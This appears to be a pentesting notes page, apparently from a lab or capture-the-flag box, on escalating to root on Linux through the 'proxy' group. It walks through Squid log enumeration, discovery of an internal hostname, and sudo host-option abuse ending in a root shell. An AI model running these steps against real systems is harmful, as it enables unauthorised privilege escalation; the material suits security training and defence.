---
title: "proxy Group Abuse | Linux Privilege Escalation"
description: >-
  User Group (proxy) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: users
layout:
  title:
    visible: true
---

# proxy Group

## What It Is

Dangerous local group memberships can expose privileged resources without requiring a kernel exploit. Groups such as docker, lxd, adm, or proxy may grant host control, sensitive log access, or configuration paths useful for lateral movement and root escalation. This specific page focuses on **User Group (proxy)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
id
groups
```

## Examples
Abuse of Proxy and Hostnames

By auditing the user's groups, we see that we belong to the proxy group. We are looking for related files:

<figure><img src="../../.gitbook/assets/image (61).png" alt=""><figcaption></figcaption></figure>

When examining the Squid logs (`/var/log/squid/access.log.1`), we look for proxy-related entries and group-owned files:

```bash
find / -group proxy 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (62).png" alt=""><figcaption></figcaption></figure>

We discover an internal subdomain: `offramp.expressway.htb`.

```bash
cat /var/log/squid/access.log.1 | grep httpp
```

<figure><img src="../../.gitbook/assets/image (63).png" alt=""><figcaption></figcaption></figure>

By checking sudo policies for this specific area, we discover that we have total permissions:

```bash
sudo -h offramp.expressway.htb -l
```

Outcome: We can execute any command as root in this host context.

<figure><img src="../../.gitbook/assets/image (66).png" alt=""><figcaption></figcaption></figure>

**Final execution for Root:**

```bash
sudo -h offramp.expressway.htb /bin/bash
```

<figure><img src="../../.gitbook/assets/image (67).png" alt=""><figcaption></figcaption></figure>
